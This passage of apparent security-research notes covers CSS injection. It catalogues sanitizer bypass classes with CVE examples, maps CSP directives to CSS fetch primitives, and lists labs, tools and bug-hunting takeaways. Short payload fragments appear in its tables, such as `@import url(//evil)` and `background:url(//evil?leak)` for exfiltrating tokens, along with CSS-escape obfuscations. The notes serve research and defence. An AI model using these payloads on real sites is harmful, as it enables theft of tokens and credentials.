| **Property allowlist but no value check** | Name passes, and the value carries `url()`, `;` or `var()` | Bleach `CSSSanitizer` (`cursor`), sanitize-html with `allowedStyles` unset, JupyterLab `url\(.*?\)`, OpenProject `RELAXED[:css]` (CVE-2026-44696), Roundcube `var()` (CVE-2026-48846) |
| **Prefix-only or unanchored regex on a value** | `100;background:url(...)` passes `^\d+` | Mistune CVE-2026-44899, Chartkick CVE-2020-16254, tarteaucitron CVE-2025-31138, Astro CVE-2026-114127, Hono CVE-2026-44458 |
| **Escaped for HTML, not for CSS** | Entity-encoding is undone before the CSS parser sees the value | MISP CVE-2026-112183, Hono CVE-2026-44458, Snipe-IT CVE-2026-86738 (encoding reversed) |
| **Regex blocklist vs CSS syntax** (escapes, comments, string `@import`) | `\000075rl(`, `u\72 l(`, `exp/**/ression`, `@import "x"` | Roundcube CVE-2026-114728 and CVE-2026-26079, SpecifyJS CVE-2026-50290, MediaWiki CVE-2011-0047 and CVE-2024-47845 |
| **Check one representation, render another** | Filter runs on a stripped/normalised copy while the original is emitted; or stripping tokens re-joins the leftovers | Roundcube CVE-2024-42010 (checked stripped CSS), Zimbra CVE-2025-66376 (stripped `@import` re-joins into `<svg onload>`), Loofah adds a round-trip check precisely for this |
| **Regex-replace allowlist leaves non-matching text untouched** | Only `prop: value` spans are examined | html_sanitize_ex CVE-2026-68747 (`@import` survives) |
| **Legacy presentational attributes** | `background=`, `bgcolor=` become CSS, outside the CSS filter | Roundcube CVE-2026-35542 (`<body background>`), WeasyPrint CVE-2026-49452 (`background`, plus SSRF), HTML Purifier's `background`→`background-image:url()` transform |
| **SVG `<style>` / SVG animation** | SVG `<style>` text is not inspected; `<animate attributeName=style/fill/filter>` writes CSS or FuncIRI after sanitizing | dom-sanitizer CVE-2026-40301, svg-sanitizer CVE-2026-117539 (also **unquoted `url()`**), Roundcube CVE-2026-35545 / CVE-2026-48848, wpForo CVE-2026-28558 (SVG avatar with CSS) |
| **Foreign content + `<style>` rawtext (mXSS)** | `<style>` is rawtext in HTML but a normal element in SVG/MathML; re-parse flips the namespace | DOMPurify CVE-2019-16728 / CVE-2020-26870, Proton Mail (svg→proton-svg rename), Bleach CVE-2021-23980, Rails CVE-2022-23519 / CVE-2024-53985-89, HtmlSanitizer .NET CVE-2023-44390, AngleSharp CVE-2026-54570 (annotation-xml integration point), SnappyMail CVE-2024-45800 |
| **`<select>` / `<noscript>` + `<style>` text** | Elements whose content model or parse differs with scripting | Rails CVE-2022-32209 / CVE-2022-23520 / CVE-2024-53989, OWASP Java CVE-2021-42575 / CVE-2025-66021 |
| **Raw-text end-tag variants** | `</style\t>` | TYPO3 CVE-2026-47344 |
| **Denylist forgot `<style>`** | `strip(script, iframe, object, form)` | FreeScout CVE-2026-40497, Open edX CVE-2026-42857 |
| **Scoping escape** | Prefixing every rule with `#id` fails against `:not(&)`, `+`, `~`, `}` | Mermaid CVE-2026-41159 / CVE-2026-50159 / CVE-2026-41148 |
| **Injection into selector syntax** (not into CSS) | Framework selector strings such as hyperscript `tag[attr=…]` | Tuta GHSA-24v3-254g-jv85 |
| **Server-side CSS processing** | The CSS parser or preprocessor touches the filesystem or network | sanitize-html CVE-2024-21501 (sourcemap probe), WeasyPrint SSRF, October CMS CVE-2026-26067 (LESS/SCSS import file read), Sabberworm CVE-2020-13756 (eval), Ruby css_parser CVE-2026-53727 (SSRF / LFI, GHSA-9pmc-p236-855h; CVE not separately verified) |

---

## Part 3: CSP and CSS

**Directive map** (CSP3 "Get the effective directive for request" and "…for inline checks", read from https://w3c.github.io/webappsec-csp/):

- Request destination `"style"` → **`style-src-elem`**. This covers `<link rel=stylesheet>` and **`@import`**; MDN's `style-src-elem` page shows an `@import` blocked by it.
- Inline check `"style"` (a `<style>` element) → `style-src-elem`.
- Inline check `"style attribute"` → **`style-src-attr`**.
- Destination `"image"` → **`img-src`** (CSS `background-image`, `list-style-image`, `cursor`, `border-image`, `content:url()`).
- Destination `"font"` → **`font-src`** (`@font-face src`, which covers unicode-range and ligature leaks).
- Fallbacks: `style-src-elem` / `style-src-attr` → `style-src` → `default-src`. MDN lists `default-src` as the fallback for font-src, img-src and style-src(-elem/-attr) among others: https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Security-Policy/default-src
- **`connect-src` does not govern CSS.** It covers script interfaces only: `ping`, `fetch()`, `fetchLater()`, XHR, WebSocket, EventSource, `sendBeacon()` (MDN connect-src). So `connect-src 'none'` does nothing against CSS exfiltration.
- **Nonces and hashes apply to `<style>` elements, not to `style` attributes.** Attributes need `'unsafe-inline'`, or `'unsafe-hashes'` plus a hash (MDN style-src / style-src-attr).
- **CSSOM gap (MDN).** Direct `el.style.prop = x` assignment is *not* blocked by CSP. `setAttribute('style')` and `cssText` are governed by `style-src-attr`. MDN says `insertRule` / `cssText` are *specified* to need `'unsafe-eval'` but browsers do not currently block them.
- **CSP3 "Strict CSP" (§8.5) is `script-src` nonce/hash + `strict-dynamic` + `base-uri` only. It puts no limit on styles, images or fonts.** A page with a perfect strict CSP is therefore fully open to CSS injection and CSS exfiltration unless `style-src` / `img-src` / `font-src` / `default-src` are also set.
- CSP3 §8.6: a policy without `default-src` cannot mitigate exfiltration, and the least-restrictive allowlist decides (e.g. `default-src 'none'; img-src *` leaks).
- CSP3 §7.2.2: CSS selectors were the textbook way to steal nonces (`script[nonce=a]{background:url(...)}`). Browsers mitigate this by **hiding the nonce content attribute** in an internal slot.
- CSP3 §7.6: on redirects the *path* of a source expression is ignored, but the host must still match. An open redirect on an allowed host only helps if the target host is also allowed.

| CSS primitive | What CSP checks | Strict CSP (scripts only) | `default-src 'self'` with no style/img overrides | Blocks it reliably |
|---|---|---|---|---|
| Injected `<style>` element | inline `style` check → style-src-elem | allowed | blocked (no `'unsafe-inline'`) | style-src-elem without `'unsafe-inline'` (nonce/hash only) |
| Injected `style=""` attribute | inline `style attribute` → style-src-attr | allowed | blocked | style-src-attr `'none'` or without `'unsafe-inline'` |
| `@import url(//evil)` / `<link rel=stylesheet>` | destination style → style-src-elem host list | allowed | blocked if the host is off-origin | host allowlist on style-src(-elem) |
| `background:url(//evil?leak)` (attribute-selector, `:has()`, sequential-import, blind exfil) | img-src | allowed | blocked if off-origin | `img-src` without the attacker host (watch `img-src *` / `https:` / `data:`-only) |
| `@font-face{src:url(//evil)}` (unicode-range, ligature/fontleak) | font-src | allowed | blocked if off-origin | font-src |
| Same-origin beacon (`img-src 'self'` + a logging/oracle endpoint on self) | img-src 'self' matches | allowed | **allowed** | only the host's own logs/endpoints; redirect hops must match host (§7.6) |
| Pure UI: overlays, `::before{content:}` spoofing, hiding, clickjacking inside the page | no fetch, so only the injection itself is checked | allowed | blocked only via the style inline checks | style-src(-attr/-elem) without `'unsafe-inline'`; frame-ancestors does **not** help (same document) |
| JS-driven `el.style.x = userInput` | not checked (MDN CSSOM note) | allowed | allowed (any url() it loads is still checked by img/font-src) | fix the code; CSP can't |

**Trusted Types does not cover CSS** (verified): the W3C spec at https://w3c.github.io/trusted-types/dist/spec/ defines **TrustedHTML, TrustedScript, TrustedScriptURL** (+ TrustedHTMLParserOptions). The strings `TrustedStyle` and `TrustedURL` do not appear anywhere. The spec's stated scope is DOM-XSS sinks. So:

- The HTML sinks (innerHTML …) are gated, but the CSS *inside* the TrustedHTML is never examined. A typical `createHTML: s => DOMPurify.sanitize(s)` policy keeps `<style>` and `style` by default (Part 2).
- Style-specific sinks (style attribute, `<style>.textContent`, CSSOM) are not TT sinks. INFERRED from the type list: TT covers `<script>` text through TrustedScript, but nothing for `<style>`.

**Prevalence of `'unsafe-inline'` for styles.** I found no primary measurement isolating `style-src 'unsafe-inline'`.

- Web Almanac 2024: `style-src` appears in only **13% of desktop / 12% of mobile** CSPs, and `default-src` in 17% / 15%. Most CSPs therefore restrict styles not at all. CSP itself is on 19% of hosts.
- For comparison, `script-src 'unsafe-inline'` is at 91% / 92% (2024) and 92% (2025).
- Real-world example: FreeScout shipped `style-src * 'self' 'unsafe-inline'` (CVE-2026-40497).
- https://almanac.httparchive.org/en/2024/security

---

## Part 4: Hands-on practice resources (URLs checked 2026-11-08)

| Resource | Type | What it teaches | URL |
|---|---|---|---|
| PortSwigger lab: *Reflected XSS protected by very strict CSP, with dangling markup attack* (Expert) | Hosted lab | Exfiltrating a CSRF token when the CSP blocks external subresources; form hijacking via dangling markup. PortSwigger noted that Chrome's dangling-markup defence broke the original solution | https://portswigger.net/web-security/cross-site-scripting/content-security-policy/lab-very-strict-csp-with-dangling-markup-attack |
| PortSwigger lab: *Reflected XSS protected by CSP, with CSP bypass* (Expert) | Hosted lab | Policy injection: how directive gaps decide what an injection can do | https://portswigger.net/web-security/cross-site-scripting/content-security-policy/lab-csp-bypass |
| PortSwigger lab: *Basic clickjacking with CSRF token protection* | Hosted lab | CSS opacity / position overlays: the UI-redress half of CSS injection | https://portswigger.net/web-security/clickjacking/lab-basic-csrf-protected |
| PortSwigger Research: *Blind CSS Exfiltration* (Heyes, 2024-01) + tool `hackvertor/blind-css-exfiltration` | Research + tool | `:has()`-based exfiltration of unknown pages under CSP when JS is not an option | https://portswigger.net/research/blind-css-exfiltration · https://github.com/hackvertor/blind-css-exfiltration |
| `PortSwigger/css-exfiltration` repo | Self-host PoC pages | One PoC directory per technique: steal-attribute-values, steal-script-contents, font.php, selector break-out, inject-filter, browser-specific n-character tricks | https://github.com/PortSwigger/css-exfiltration |
| `d0nutptr/sic` | Tool | Sequential Import Chaining: recursive `@import` to leak a whole token in one visit | https://github.com/d0nutptr/sic |
| `dxa4481/cssInjection` | PoC | Stealing CSRF tokens with CSS, no iframes | https://github.com/dxa4481/cssInjection |
| `adrgs/fontleak` | Tool | Fast text-node exfil with ligature fonts (`font-src` path) | https://github.com/adrgs/fontleak |
| `Freilichtbuehne/css-selector-exploit` | PoC | Attribute-selector exfil of HTML attributes | https://github.com/Freilichtbuehne/css-selector-exploit |
| 0CTF/TCTF 2023 "newdiary" write-up | CTF | One-shot CSS injection under CSP | https://waituck.sg/2023/12/11/0ctf-2023-newdiary-writeup.html |
| OWASP WSTG: Testing for CSS Injection | Methodology | Test cases and impact framing | https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/11-Client-side_Testing/05-Testing_for_CSS_Injection |
| XS-Leaks Wiki: CSS Injection | Reference | CSS as an XS-leak primitive | https://xsleaks.dev/docs/attacks/css-injection/ |
| Hacksplaining: CSS injection lesson | Interactive tutorial | Beginner walkthrough | https://www.hacksplaining.com/lessons/css-injection |
| Voorivex: *CSS Data Exfiltration to Steal OAuth Token* | Real bug write-up | Chaining CSS exfil to OAuth-token theft (a bounty-grade impact pattern) | https://blog.voorivex.team/css-data-exfiltration-to-steal-oauth-token |
| PayloadsAllTheThings: CSS Injection | Payload list | Payload catalogue | https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/CSS%20Injection/README.md |
| TryHackMe "Content Security Policy" room | Hosted room | CSP-bypass exfiltration. **UNVERIFIED**: tryhackme.com returned a bot checkpoint; known only from a third-party write-up | https://tryhackme.com/room/csp |
| Local lab (own KB) | Self-host | `labs/css_csp_lab.py`: reflected CSS/HTML under switchable CSP, including the `style-src-attr` and `form-action` branches | ~/kb/ref/client-side/labs/EXERCISES.md |
| Self-host vulnerable builds (from Part 1) | Self-host | Reproduce real CVEs: Roundcube 1.6.7 (CVE-2024-42010), Mermaid 11.14.0 (`themeCSS :not(&)`, `classDef`), Mistune 3.2.0, Grav 2.0.0-rc.8, FreeScout 1.8.212, HedgeDoc 1.x (`<style>` by design) | see Part 1 rows |

No dedicated HackTheBox CSS-injection box or challenge could be verified.

---

## Takeaways for hunting (derived from the above)

1. **Webmail is the top recurring class.** Roundcube alone has 8 CSS / remote-content CVEs in 2024-2026, each fixing a different blind spot: comments, `var()`, CSS escapes, legacy `background`, SVG animate (two variants), an `@import` smuggle, and the style sanitizer. Zimbra's `@import` bug reached CISA KEV. The bug class is "make the client fetch a remote URL despite remote-content blocking", and every new CSS syntax feature is a candidate bypass.
2. **Diagram/markdown libraries spread one bug to many products** (Mermaid led to YouTrack twice). Check the Mermaid version, `securityLevel` and directive handling on any target that renders diagrams.
3. **The high-severity impacts that recur** are CSRF-token or nonce exfiltration leading to privilege escalation or ATO (FreeScout, Snipe-IT, Stackable, Swagger UI), credential exfil past a domain allowlist (Splunk), and `</style>` breakout to XSS (Apostrophe, NiceGUI CVE-2025-66469).
4. **DOMPurify defaults keep CSS, and a "strict CSP" does not touch styles.** Any target with DOMPurify + a strict CSP + no `img-src`/`style-src` is CSS-exfil-capable by construction.
